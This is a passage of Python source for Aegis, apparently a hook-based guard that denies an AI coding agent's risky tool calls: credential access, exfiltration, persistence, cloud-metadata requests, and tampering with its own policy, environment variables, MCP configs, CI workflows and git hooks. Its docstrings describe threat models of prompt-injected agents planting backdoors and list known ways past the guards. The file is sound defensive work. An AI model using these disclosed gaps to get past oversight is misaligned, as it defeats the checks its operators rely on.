"""Built-in, secure-by-default rules.

Each rule is ``(Event, Policy) -> Decision | None`` (None = no opinion); the engine
runs built-ins, then registered plugin rules, then the user's declarative rules,
first-deny-wins, fail-open per rule. Custom rules (orgs / MCP providers) use the
same signature and read ``policy`` for their own config — see ``aegis.plugins``.

Tiers: rogue-session gate + containment + self-protection are NOT escapable;
destructive git/delete are escapable with an explicit '# aegis-allow'.
"""
from __future__ import annotations

import fnmatch
import json
import os
import posixpath
import re
import shlex
import stat
import subprocess
import time
import urllib.parse
from typing import Optional

from . import normalize, patterns, review
from .events import ActionClass, Event, HookEvent
from .policy import Action, Decision

_URL_RE = re.compile(r"https?://([^/\s'\"]+)", re.IGNORECASE)


def _cmd(ev: Event) -> str:
    return str((ev.args or {}).get("command") or "")


def _path(ev: Event) -> str:
    a = ev.args or {}
    # Beyond Claude Code's own arg names, cover the common key names third-party
    # MCP filesystem-server tools use for their target path (varies by server —
    # e.g. target_file/filename/file/uri) so path-based guards see MCP-tool writes,
    # not just Edit/Write. Purely additive: widens detection, never narrows it.
    return str(a.get("file_path") or a.get("path") or a.get("notebook_path")
               or a.get("target_file") or a.get("targetFile") or a.get("filename")
               or a.get("file") or a.get("uri") or a.get("filePath") or "")


def _is_shell(ev: Event) -> bool:
    return ev.action == ActionClass.SHELL


def _is_agent() -> bool:
    return bool(os.environ.get("AEGIS_AGENT_NAME"))


def _shell_scan(ev: Event) -> str:
    """De-obfuscated scan surface for a shell command — sees through quoting,
    encoding, and inner interpreters (bash -c / powershell -enc / base64 | sh)."""
    return normalize.scan_surface(_cmd(ev)) if _is_shell(ev) else ""


def _override_allowed(ev: Event, extra: str = "") -> bool:
    """The '# aegis-allow' / '-- aegis-allow' escape — honored ONLY for a human /
    orchestrator. A spawned agent (AEGIS_AGENT_NAME set) cannot wave itself past an
    escapable guard."""
    if _is_agent():
        return False
    return bool(patterns.OVERRIDE_RE.search(_cmd(ev) + " " + (extra or "")))


def _sql_text(ev: Event) -> str:
    """SQL/migration text from a DB tool's args (query/sql/statement/migration) and,
    for a shell call, the de-obfuscated command — so one rule covers psql AND a DB
    MCP tool, even when the SQL is wrapped/encoded."""
    a = ev.args or {}
    parts = [a.get("query"), a.get("sql"), a.get("statement"), a.get("migration")]
    if _is_shell(ev):
        parts.append(_shell_scan(ev))
    return " ".join(str(p) for p in parts if p)


def _flatten_strings(v, _depth: int = 0) -> list:
    """Every string/number leaf inside a (possibly nested) arg value. MCP tool
    args are arbitrary JSON, so a target URL can sit under any key name, at any
    depth (e.g. {"input": {"url": "..."}}) — QA review (independent agent,
    round 1) found a fixed key-name allowlist here was a bypass: any MCP tool
    naming its URL argument something other than the guessed set (url/query/
    uri/endpoint/command) sailed straight through untouched. Depth cap raised
    12 -> deep enough for any realistic tool-arg schema (round 3 QA found the
    original cap of 4 silently dropped a 5-level-deep target) while still
    bounding recursion against a pathological/cyclic payload."""
    if _depth > 12:
        return []
    if isinstance(v, str):
        return [v]
    if isinstance(v, (int, float)) and not isinstance(v, bool):
        return [str(v)]
    if isinstance(v, dict):
        out = []
        for x in v.values():
            out.extend(_flatten_strings(x, _depth + 1))
        return out
    if isinstance(v, (list, tuple)):
        out = []
        for x in v:
            out.extend(_flatten_strings(x, _depth + 1))
        return out
    return []


def _net_text(ev: Event) -> str:
    """All string/number argument content for a network-shaped tool call
    (WebFetch/WebSearch, or an MCP tool that reaches the network) — scans every
    value rather than a fixed set of key names, since the argument that carries
    the target URL varies by tool/server with no fixed convention across MCP
    servers."""
    return " ".join(_flatten_strings(ev.args or {}))


def _egress_host(ev: Event) -> Optional[str]:
    a = ev.args or {}
    for v in (a.get("url"), a.get("command"), a.get("query")):
        if v:
            m = _URL_RE.search(str(v))
            if m:
                return m.group(1).split("@")[-1].split(":")[0].lower()
    return None


# ---- rogue-session gate + honeypot: never escapable ----------------------------
def rule_attest_session(ev: Event, policy=None) -> Optional[Decision]:
    """On SessionStart, a process claiming an agent identity (AEGIS_AGENT_NAME)
    without a valid signed token is rogue. MONITOR by default (log + allow); under
    AEGIS_IDENTITY_ENFORCE the session is REAPED and the honeypot challenge surfaced."""
    if ev.event != HookEvent.SESSION_START:
        return None
    name = os.environ.get("AEGIS_AGENT_NAME")
    if not name:
        return None
    from . import identity
    if identity.current() is not None:
        return None
    from . import attest
    verdict = attest.classify({
        "agent": name,
        "model": os.environ.get("AEGIS_AGENT_MODEL"),
        "operator": os.environ.get("AEGIS_AGENT_OPERATOR"),
        "token": os.environ.get("AEGIS_AGENT_TOKEN"),
    })
    attest.record(verdict, source=os.environ.get("AEGIS_SESSION_ID") or name)
    if not identity.enforce_enabled():
        return None
    from . import reaper
    reaper.kill_session()
    return Decision(Action.DENY, "rogue-agent-reaped",
                    f"Rogue agent session terminated: claims identity '{name}' without a "
                    f"valid signed token. {attest.ATTEST_CHALLENGE}")


# ---- containment: never escapable ----------------------------------------------
def rule_containment(ev: Event, policy=None) -> Optional[Decision]:
    # Cloud-metadata SSRF is checked on a SEPARATE surface from the rest of this
    # function: only actions that actually reach the network (a shell command,
    # a WebFetch, or an MCP tool call) can trigger it. It deliberately does NOT
    # scan Read/Edit/Write path+content like CRED_RE does below — a file that
    # merely MENTIONS the address (docs, a firewall/NetworkPolicy rule that
    # blocks it, this guard's own tests) is not a fetch and must not be denied —
    # QA review (independent agent, round 1) caught this as a false positive
    # that would have made an Aegis-governed agent unable to even write about
    # the address it's supposed to protect against. WebSearch is excluded too
    # (round 2): a search QUERY never makes the agent's own network stack reach
    # an attacker-chosen host — the search provider does the fetching — so
    # "how does the 169.254.169.254 SSRF work" as research is not an attempt to
    # reach it and must not trip a non-escapable guard.
    #
    # The shell branch is a bare substring search (matching every other
    # containment pattern's style) EXCEPT for the narrow, closed-form
    # CLOUD_METADATA_MENTION_ONLY_RE carve-out (grep/git-commit/echo — see its
    # docstring in patterns.py for why a positive fetch-verb requirement was
    # tried and rejected: it under-blocks far worse than this over-blocks).
    # WebFetch/MCP need no carve-out: the tool call itself IS the fetch, so
    # mere presence of the address in its target argument is already the
    # attempt.
    is_shell = _is_shell(ev)
    if is_shell:
        text = _shell_scan(ev)
        metadata_hit = (bool(patterns.CLOUD_METADATA_RE.search(text))
                         and not patterns.CLOUD_METADATA_MENTION_ONLY_RE.search(text))
    elif ev.action == ActionClass.MCP or (
            ev.action == ActionClass.NET and (ev.tool or "").strip().lower() != "websearch"):
        metadata_hit = bool(patterns.CLOUD_METADATA_RE.search(_net_text(ev)))
        text = None  # handled above; not a shell/read/edit/write shape below
    elif ev.action in (ActionClass.READ, ActionClass.EDIT, ActionClass.WRITE):
        text = _path(ev) + " " + str((ev.args or {}).get("content") or "")
        metadata_hit = False
    else:
        return None
    if metadata_hit:
        return Decision(Action.DENY, "containment-cloud-metadata",
                        "Access to the cloud instance-metadata service is blocked — this "
                        "endpoint hands out live IAM/service-account credentials to "
                        "anything on-box, no auth required, and is a classic SSRF-to-"
                        "credential-theft path.")
    if text is None or not text.strip():
        return None
    if patterns.CRED_RE.search(text):
        return Decision(Action.DENY, "containment-credentials",
                        "Access to credential stores (SSH / cloud keys, browser logins, "
                        "OS vault) is blocked.")
    if _is_shell(ev) and patterns.PERSIST_RE.search(text):
        return Decision(Action.DENY, "containment-persistence",
                        "Installing persistence (autorun, scheduled tasks, services, "
                        "startup) is blocked.")
    if _is_shell(ev) and patterns.EXFIL_RE.search(text):
        return Decision(Action.DENY, "containment-exfiltration",
                        "Uploading local files to the network is blocked.")
    if _is_shell(ev) and patterns.CLOUD_EXFIL_RE.search(text):
        return Decision(Action.DENY, "containment-cloud-exfiltration",
                        "Uploading local files to a cloud storage bucket/container "
                        "(aws s3 / gsutil / az storage / rclone) is blocked.")
    if _is_shell(ev) and patterns.ENV_DUMP_EXFIL_RE.search(text):
        return Decision(Action.DENY, "containment-env-exfiltration",
                        "Dumping the process environment (env / printenv / export -p / "
                        "Get-ChildItem Env:) into a network call is blocked — the "
                        "environment routinely holds live secrets (API keys, tokens, "
                        "DATABASE_URL) with no file ever touched.")
    return None


# ---- self-protection: never escapable ----------------------------------------
def rule_self_protect(ev: Event, policy=None) -> Optional[Decision]:
    if _is_shell(ev):
        cmd = _shell_scan(ev)
        if patterns.AEGIS_UNINSTALL_RE.search(cmd):
            return Decision(Action.DENY, "self-protect",
                            "Running `aegis uninstall` is blocked.")
        if patterns.AEGIS_PULL_RE.search(cmd):
            return Decision(Action.DENY, "self-protect",
                            "Running `aegis pull` is blocked — overwriting policy from a "
                            "shell is a self-protect violation.")
        if (patterns.CONFIG_DIR_RE.search(cmd) or patterns.AEGIS_SOURCE_RE.search(cmd)
                # find's -path/-name predicates can name a protected file without the
                # command ever containing its path as one contiguous string — see
                # FIND_PROTECTED_RE's docstring in patterns.py. find_protected_hit(),
                # not a bare .search() on FIND_PROTECTED_RE alone — see FIND_WORD_RE's
                # comment in patterns.py for why this must stay a two-piece check.
                or patterns.find_protected_hit(cmd)) and (
                patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
                or patterns.WRITE_REDIRECT_RE.search(cmd)
                or patterns.COPY_WRITE_VERB_RE.search(cmd)
                # in-place edit (sed -i / perl -i / batch vim/ex) neither deletes,
                # moves, redirects, nor copies-over — it was the one write shape this
                # guard didn't check, letting an agent rewrite policy/settings/source
                # in place without tripping "never escapable" self-protection.
                or patterns.INPLACE_WRITE_RE.search(cmd)):
            return Decision(Action.DENY, "self-protect",
                            "Writing/deleting/moving Aegis's own config, policy, or engine "
                            "source is blocked.")
        return None
    if ev.action in (ActionClass.EDIT, ActionClass.WRITE):
        p = _path(ev)
        if patterns.ENFORCEMENT_PATH_RE.search(p) or patterns.AEGIS_SOURCE_RE.search(p):
            return Decision(Action.DENY, "self-protect",
                            "Editing Aegis's own config or engine source is blocked.")
        if patterns.AEGIS_SKILL_PATH_RE.search(p):
            return Decision(Action.DENY, "self-protect",
                            "Editing Aegis's shipped skills (.claude/skills/aegis-*) is "
                            "blocked — they carry the compliance guidance blocked agents "
                            "are pointed at.")
    if ev.action == ActionClass.MCP:
        # MCP filesystem tools reach the same files Edit/Write do (QA,
        # hooks-disable-protect round 2: `mcp__filesystem__write_file` to
        # .claude/settings.json, `move_file` of .claude, `delete_file` in
        # .aegis/policies all evaluated to ALLOW). Only path-valued args
        # count (never file CONTENT that mentions a path), and a tool that is
        # a read by its own name is not gated.
        op = re.sub(r"^git[_-]", "", str(ev.tool or "").split("__")[-1], flags=re.IGNORECASE)
        if _AGENT_RULES_READ_TOOL_RE.match(op) and not _AGENT_RULES_WRITE_WORD_RE.search(op):
            return None
        moving = bool(re.search(r"move|rename|delet|remov|\brm\b|unlink|trash", op, re.IGNORECASE))
        for raw in [_path(ev)] + _hd_pathish_values(ev.args or {}):
            if not isinstance(raw, str) or not raw:
                continue
            for f in _hd_target_forms(ev, raw):
                if (patterns.ENFORCEMENT_PATH_RE.search(f) or patterns.AEGIS_SOURCE_RE.search(f)
                        or patterns.AEGIS_SKILL_PATH_RE.search(f)
                        or (moving and patterns.CONFIG_DIR_RE.search(f + "/"))):
                    return Decision(Action.DENY, "self-protect",
                                    f"An MCP tool call ({ev.tool}) names '{raw}', part of "
                                    "Aegis's own config, policy, hooks or engine source — "
                                    "writing, moving or deleting it is blocked.")
    return None


# ---- Aegis's own trust-boundary env vars: never escapable --------------------
_AEGIS_ENV_MSG = ("AEGIS_NO_BUILTINS / AEGIS_PLUGINS / AEGIS_POLICIES / "
                  "AEGIS_HOME / AEGIS_AUDIT / AEGIS_PROJECT / AEGIS_WORKSPACE")


def rule_aegis_env_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block setting any of Aegis's seven trust-boundary environment
    variables — ``AEGIS_NO_BUILTINS``, ``AEGIS_PLUGINS``, ``AEGIS_POLICIES``,
    ``AEGIS_HOME``, ``AEGIS_AUDIT``, ``AEGIS_PROJECT``, ``AEGIS_WORKSPACE`` —
    from a shell command, or by planting the assignment in a file that
    something actually loads into a process environment (a project ``.env``,
    a Dockerfile ``ENV`` line, a ``docker-compose.yml``/Kubernetes ``env:``
    block, a wrapper script, a shell profile).

    THREAT MODEL: every other guard in this file assumes the enforcement
    engine ITSELF is intact — that built-in rules run, that policy is loaded
    from the location a human configured, that confinement holds, that a
    decision lands in the real audit log. These seven env vars are read
    directly by ``aegis.config`` / ``aegis.engine`` / ``aegis.plugins`` /
    ``aegis.rules._confine_root`` / ``aegis.lifecycle._common.confine_root``
    at process start, before any policy rule ever runs, so setting one
    touches no path ``ENFORCEMENT_PATH_RE``/``CONFIG_DIR_RE``/
    ``AEGIS_SOURCE_RE`` (self-protect, above) recognize at all — yet each is
    a full or partial bypass of the thing self-protect (or, for the last
    two, ``rule_workspace_confine``) exists to protect:

    - ``AEGIS_NO_BUILTINS`` — ``engine.py``'s ``_builtins_enabled()`` skips
      EVERY built-in rule in this file outright the moment it's truthy. Every
      guard above and below this one, gone in one shot; only registered
      plugin rules and the user's own declarative policy still run.
    - ``AEGIS_PLUGINS`` — ``aegis.plugins.load_modules()`` imports the named
      Python module(s) and runs whatever they register as rule functions
      INSIDE the same trusted process that decides allow/deny for every
      future tool call this session makes. Unlike every other RCE-shaped
      guard in this file, this isn't code running "in the sandbox the agent
      already has" — it's arbitrary code running ON the enforcement boundary
      itself, with the authority to shape (or simply not raise) every
      decision after it loads.
    - ``AEGIS_POLICIES`` — ``config.policy_dir()`` resolves the ENTIRE policy
      directory here instead of ``./.aegis/policies``, so self-protect's own
      path patterns (which only recognize the conventional ``.aegis``
      location) never see the write that plants a permissive
      ``default_action: allow`` or a malicious ``plugins:`` entry at the new
      location — the policy file itself can look completely untouched.
    - ``AEGIS_HOME`` — relocates ``~/.aegis`` (both the policy dir and the
      audit path fall back through it) the same way, one level up.
    - ``AEGIS_AUDIT`` — redirects the audit log Aegis appends every decision
      to. SECURITY.md lists "audit log tampering or suppression" as
      explicitly in scope; this is exactly that — an agent's own denied
      actions, or the fact that any of these vars was ever set, never reach
      the real ``~/.aegis/audit.jsonl`` a human or ``aegis report`` would
      check.
    - ``AEGIS_PROJECT`` / ``AEGIS_WORKSPACE`` — added after independent QA
      review (round 2) of this very guard flagged the identical
      engine-reads-env-before-any-rule-runs shape one guard over:
      ``_confine_root()`` (this file) and its lifecycle-hook mirror both
      resolve the confinement root as ``identity claim -> AEGIS_PROJECT ->
      policy.workspace.root -> AEGIS_WORKSPACE -> policy.project`` —
      ``AEGIS_PROJECT`` outranks even the operator's own configured
      ``policy.workspace.root``. Setting either from inside the session
      widens (or relocates) the root ``rule_workspace_confine`` — the ONE
      OTHER never-escapable guard in this file — treats as the sandbox
      boundary, without that guard's own path patterns ever seeing a write
      to a path they recognize.

    Deliberately does NOT gate ``AEGIS_ALLOW_*`` (the per-guard escape
    hatches ``ci_workflow``/``mcp_config``/``claude_hooks``/etc. already
    document — a DESIGNED, human-set-only override each of those guards
    explains is unreachable to a spawned agent, not a gap) or
    ``AEGIS_IDENTITY_ENFORCE``/``AEGIS_FAIL_CLOSED`` (both make Aegis
    STRICTER when set — there is nothing to protect by blocking a knob an
    attacker would only ever want to turn the other way, and this session
    can't unset an env var a human already exported before launch anyway).

    Never escapable — no ``# aegis-allow``, no ``AEGIS_ALLOW_*`` policy knob,
    no ``mode: ask``/``monitor`` — the same posture as ``rule_containment``
    and ``rule_self_protect`` above: this guard exists to keep THOSE guards
    (and every other one in this file) intact, so it cannot itself be waved
    through by anything the session under enforcement controls. A human who
    genuinely needs to reconfigure Aegis this way (including a legitimate
    ``AEGIS_PROJECT``/``AEGIS_POLICIES`` relocation — both are documented,
    supported ways to point Aegis elsewhere) does it directly, outside the
    agent-mediated tool-call loop this guard watches, the same reasoning
    self-protect's own "No" (not even "human only") already applies to
    editing ``.aegis`` by hand — this guard only ever sees a HOOKED tool
    call, never a human's own pre-launch shell.

    The Edit/Write/MCP branch additionally requires the target path to look
    like something that actually gets loaded into a process environment
    (``patterns.env_carrier_path_hit()`` — a ``.env``, a Dockerfile, a
    ``Procfile``, a ``.yml``/``.yaml``, a shell/wrapper script, OR a shell
    startup/profile dotfile) before scanning content at all. QA round 1
    (independent adversarial review) found an earlier, path-unrestricted
    draft hard-denied ORDINARY DOCUMENTATION — a README or troubleshooting
    doc showing ``AEGIS_PLUGINS=my_org.rules`` as an example, or a bulleted
    ``AEGIS_HOME: relocates the audit log`` description — with no escape
    hatch at all, since this guard has none by design. QA round 3
    (independent verification of the round-1/round-2 fixes) then found that
    fix itself had silently DROPPED coverage for a shell startup/profile
    dotfile (``~/.bashrc``, ``~/.zshrc``, a PowerShell ``$PROFILE``, ...) —
    no recognized extension, so it fell through to
    ``rule_shell_persist_protect``'s own human-approvable ``ASK``, a real
    downgrade of a guard whose whole point is having no escape hatch.
    ``env_carrier_path_hit()`` now also matches ``patterns.SHELL_RC_PATH_RE``
    to close that. The shell branch has no path restriction at all (a shell
    command is inherently active, not documentation — the same reasoning
    containment/self-protect already apply to their own unconditional shell
    scans).

    Known gaps, disclosed rather than silently accepted: a value assembled
    indirectly (shell variable concatenation, a templating step, a value
    written across two separate Edit calls whose diff never repeats the var
    name in one call) defeats the content check, the same "computed
    indirectly" class every sibling ``*_protect`` guard in this file already
    accepts; a bare backslash before an ordinary character
    (``AEGIS_PLU\\GINS=x``) survives bash's own parse but not
    ``normalize.scan_surface``'s de-obfuscation, the identical shared gap
    ``rule_direnv_protect``'s own docstring already discloses for
    ``~/.ba\\shrc`` — QA round 1 confirmed it reproduces here too, not a new
    gap, the shared normalization layer's to fix; a direct fetch-to-file
    write (``curl -o .env ...``) is covered by ``rule_fetch_to_file_protect``'s
    own backstop only if ``.env``/``.yml``/``.yaml`` are added to its target
    list, which they are not today; and, like ``rule_ci_workflow_protect``,
    this only reaches env vars that end up somewhere Aegis's own hook can see
    (a tracked or working-tree file, or the command text) — a value exported
    in a shell Aegis's hook is never invoked from at all (a human's own
    interactive terminal) is outside any hook-based guard's reach by
    construction, not specific to this one; and the carrier-path check added
    in QA round 1 inherits ``_path()``'s own recognized-key-name limitation —
    a third-party MCP tool naming its target argument outside that fixed set
    is invisible to the path gate the same way it already is for every other
    path-then-content guard in this file (``rule_claude_hooks_protect``,
    ``rule_package_manifest_protect``, ...)."""
    if _is_shell(ev):
        if patterns.AEGIS_ENV_BYPASS_RE.search(_shell_scan(ev)):
            return Decision(Action.DENY, "aegis-env-protect",
                            f"Setting one of Aegis's own trust-boundary env vars "
                            f"({_AEGIS_ENV_MSG}) is blocked — each disables, "
                            "redirects, or injects code into the enforcement engine "
                            "itself, not just this one command.")
        return None
    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        if not patterns.env_carrier_path_hit(_path(ev)):
            return None
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else " ".join(_flatten_strings(a))
        if content and patterns.AEGIS_ENV_BYPASS_RE.search(content):
            return Decision(Action.DENY, "aegis-env-protect",
                            f"Planting an assignment to one of Aegis's own "
                            f"trust-boundary env vars ({_AEGIS_ENV_MSG}) is blocked "
                            "— each disables, redirects, or injects code into the "
                            "enforcement engine itself, wherever it later gets "
                            "loaded into the environment.")
    return None


# ---- MCP server-config protection: escapable with human confirmation ---------
def _mcp_config_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_mcp_config_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block writes to MCP server-definition config files (``.mcp.json``,
    ``~/.claude.json``'s ``mcpServers``, and the Cursor/VS Code/Windsurf/Claude
    Desktop equivalents) and CLI ``mcp add`` registration.

    A server entry's ``command``/``args``/``url``/``env`` is auto-executed on every
    FUTURE session start. A hijacked or prompt-injected agent that plants or edits
    one plants a durable, cross-session backdoor — via a plain Edit/Write, an MCP
    filesystem tool, a shell redirect/delete/in-place-edit/copy onto the path, or a
    CLI's own ``mcp add`` subcommand (which mutates the config without any file write
    the Edit/Write hook would see). Distinct from self-protect (Aegis's own config)
    and containment/persistence (OS-level only) — neither covers this surface.

    Config (``policy.mcp_config``): ``mode`` (deny|ask|monitor|off, default deny),
    ``allow`` (regexes on the path/command that skip the gate — a repo's own trusted
    setup script, say). ``ask`` surfaces the change to a human for interactive
    approval (like ``install_review``) instead of a hard deny; ``monitor`` logs the
    would-be decision to the audit and allows.

    Escapable only by a human: a trailing '# aegis-allow' on the *shell* form (the
    natural place for it — there's no syntax-safe way to embed a comment inside a
    JSON Edit/Write payload), or the env toggle ``AEGIS_ALLOW_MCP_CONFIG=1`` set by
    the orchestrator/human before launch for the Edit/Write/MCP-tool form. A spawned
    agent cannot set its own env for a hook invocation it doesn't control, so neither
    path is agent-self-escapable."""
    cfg = getattr(policy, "mcp_config", None) or {}
    mode = str(cfg.get("mode", "deny")).lower()
    if mode == "off":
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p or not patterns.MCP_CONFIG_PATH_RE.search(p):
            return None
        if os.environ.get("AEGIS_ALLOW_MCP_CONFIG") or _mcp_config_allowed_by_policy(cfg, p):
            return None
        would = Decision(action, "mcp-config-protect",
                         f"MCP server config '{p}' is being written — a new or "
                         "modified server entry (command/args/url/env) runs "
                         "automatically on every future session, a durable backdoor. "
                         "Review the change, then confirm with "
                         "AEGIS_ALLOW_MCP_CONFIG=1; a spawned agent cannot set this.")
        if mode == "monitor":
            _record_monitor(ev, would, "mcp-config-protect-monitor")
            return None
        return would

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        touches_config = bool(patterns.MCP_CONFIG_PATH_RE.search(cmd)) and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd))
        cli_add = patterns.MCP_CLI_ADD_RE.search(cmd)
        if not (touches_config or cli_add):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_MCP_CONFIG")
                or _mcp_config_allowed_by_policy(cfg, _cmd(ev))):
            return None
        would = Decision(action, "mcp-config-protect",
                         "MCP server configuration is being modified from a shell — "
                         "this can register a new tool server that runs "
                         "automatically on every future session. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_MCP_CONFIG=1; a spawned "
                         "agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "mcp-config-protect-monitor")
            return None
        return would
    return None


# ---- CI/CD workflow-definition protection: escapable with human confirmation --
def _ci_workflow_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_ci_workflow_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a CI/CD pipeline-definition file (GitHub Actions
    workflows and composite actions, GitLab CI, CircleCI, Azure Pipelines, Travis,
    Jenkinsfile, Drone, Bitbucket Pipelines, Buildkite, Cloud Build, AppVeyor).

    A pipeline step runs autonomously on a FUTURE, DIFFERENT machine (the CI
    runner) that typically holds MORE privilege than the current session (deploy
    keys, cloud IAM, publish tokens, a write-scoped GITHUB_TOKEN, org secrets). A
    hijacked or prompt-injected agent that plants or edits a step here — a
    secret-exfiltrating `run:` line, a `pull_request_target` trigger over
    untrusted fork code, a step that leaks `${{ secrets.* }}` into a log/artifact
    — plants a backdoor that never executes in THIS guarded session at all (no
    shell/network guard here ever sees it fire) and self-triggers on the next
    push/PR/build with no further agent action needed. Distinct from
    mcp_config_protect (same-machine, next-session auto-exec) and
    self-protect/containment (this session/host only) — neither covers a payload
    that only runs on a remote CI runner later.

    Config (``policy.ci_workflow``): ``mode`` (deny|ask|monitor|off, default ask),
    ``allow`` (regexes on the path/command that skip the gate — a repo's own
    trusted bot-authored dependency-bump PRs, say). Defaults to ``ask`` rather than
    a hard deny (unlike mcp_config_protect, which defaults to deny) because editing
    a CI workflow is routine, common dev work — bumping an action version, adding a
    test-matrix entry — unlike planting an MCP server, which is rare; ``ask`` keeps
    a human in the loop on every change (the agent never decides — see README) with
    no pre-session setup required, the same reasoning ``rule_install_review`` uses
    for defaulting to ``ask`` over ``deny``. ``deny`` is still available for a
    stricter posture; ``monitor`` logs the would-be decision to the audit and
    allows.

    Escapable only by a human: a trailing '# aegis-allow' on the *shell* form, or
    the env toggle ``AEGIS_ALLOW_CI_WORKFLOW=1`` set by the orchestrator/human
    before launch for the Edit/Write/MCP-tool form. A spawned agent cannot set its
    own env for a hook invocation it doesn't control, so neither path is
    agent-self-escapable."""
    cfg = getattr(policy, "ci_workflow", None) or {}
    mode = str(cfg.get("mode", "ask")).lower()
    if mode == "off":
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p or not patterns.CI_WORKFLOW_PATH_RE.search(p):
            return None
        if os.environ.get("AEGIS_ALLOW_CI_WORKFLOW") or _ci_workflow_allowed_by_policy(cfg, p):
            return None
        would = Decision(action, "ci-workflow-protect",
                         f"CI/CD pipeline definition '{p}' is being written — a step "
                         "added here runs on a FUTURE CI run, on a different machine, "
                         "typically with more privilege (deploy keys, cloud IAM, a "
                         "write-scoped GITHUB_TOKEN) than this session. Review the "
                         "change, then confirm with AEGIS_ALLOW_CI_WORKFLOW=1; a "
                         "spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "ci-workflow-protect-monitor")
            return None
        return would

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        # CI_WORKFLOW_FIND_RE catches `find -path/-name/-regex` naming the target
        # without ever writing its path as one contiguous string (same reason
        # rule_self_protect pairs FIND_PROTECTED_RE alongside its own path
        # patterns — see that pattern's docstring). FORCED_LINK_WRITE_RE catches
        # `ln -f`/`New-Item -Force`, a write shape none of the other four verb
        # patterns below recognize (QA finding, round 1).
        names_workflow = bool(patterns.CI_WORKFLOW_PATH_RE.search(cmd)
                               or patterns.ci_workflow_find_hit(cmd))
        touches_workflow = names_workflow and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd))
        if not touches_workflow:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_CI_WORKFLOW")
                or _ci_workflow_allowed_by_policy(cfg, _cmd(ev))):
            return None
        would = Decision(action, "ci-workflow-protect",
                         "CI/CD pipeline configuration is being modified from a shell "
                         "— a step added here runs on a future CI run, on a different "
                         "machine, typically with more privilege than this session. A "
                         "human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_CI_WORKFLOW=1; a spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "ci-workflow-protect-monitor")
            return None
        return would
    return None


# ---- git-hooks protection: escapable with human confirmation -----------------
def _git_hooks_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_git_hooks_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a Git hook (``.git/hooks/pre-commit``, ``pre-push``,
    ``post-checkout``, ...) and redirecting git to an attacker-controlled hooks
    directory via ``core.hooksPath``.

    A hook runs with the invoking user's full privileges on the very next
    matching git operation — the human's next commit/push/checkout, not just
    this session — with no further agent action needed, the same "runs later,
    unattended" shape as ``rule_mcp_config_protect`` (next-session auto-exec) and
    ``rule_ci_workflow_protect`` (next-CI-run auto-exec). Worse than either: a
    file under ``.git/hooks/`` is NEVER tracked by git itself, so it has no diff,
    shows in no ``git status``, and survives no code review — the most invisible
    durable backdoor of the three. ``core.hooksPath`` is a second, independent
    path to the same outcome: it redirects git to run hooks from an arbitrary
    directory the agent staged a script in beforehand, so a bare path check on
    ``.git/hooks/`` alone cannot see it — a ``--global``/``--system`` scoped
    redirect widens the blast radius to every repo the human ever touches.

    Config (``policy.git_hooks``): ``mode`` (deny|ask|monitor|off, default ask),
    ``allow`` (regexes on the path/command that skip the gate — a repo's own
    trusted ``pre-commit install``/husky setup, say). Defaults to ``ask`` for the
    same reason ``rule_ci_workflow_protect`` does: installing a pre-commit/husky
    hook is routine, sanctioned dev work, unlike planting an MCP server.

    Escapable only by a human: a trailing '# aegis-allow' on the *shell* form, or
    the env toggle ``AEGIS_ALLOW_GIT_HOOKS=1`` set by the orchestrator/human
    before launch for the Edit/Write/MCP-tool form. A spawned agent cannot set
    its own env for a hook invocation it doesn't control, so neither path is
    agent-self-escapable.

    Honest scope: this is a path-string match on the standard hook directory
    (including a submodule's real `.git/modules/<name>/hooks/` location) and
    hook names (see ``patterns.py`` for the full githooks(5) list) plus a
    ``core.hooksPath`` command/content match — the same denylist trade-offs as
    every other guard in this file (``find``-indirection, forced-link swaps,
    and archive/sync tools (rsync/tar/unzip/`install -m`) are covered the way
    ``rule_ci_workflow_protect``'s equivalents are). Known residual gaps, same
    spirit as this file's other disclosed denylist limits: a hook name outside
    the standard set; a shell command that computes the hook path indirectly
    across variable assignments; an MCP tool naming its target argument
    outside ``_path()``'s recognized key list; a fully relocated git dir via
    ``--separate-git-dir``/a `.git` pointer file with no "modules" in the
    path; and ``GIT_CONFIG_GLOBAL``/``GIT_CONFIG_SYSTEM`` redirecting to a
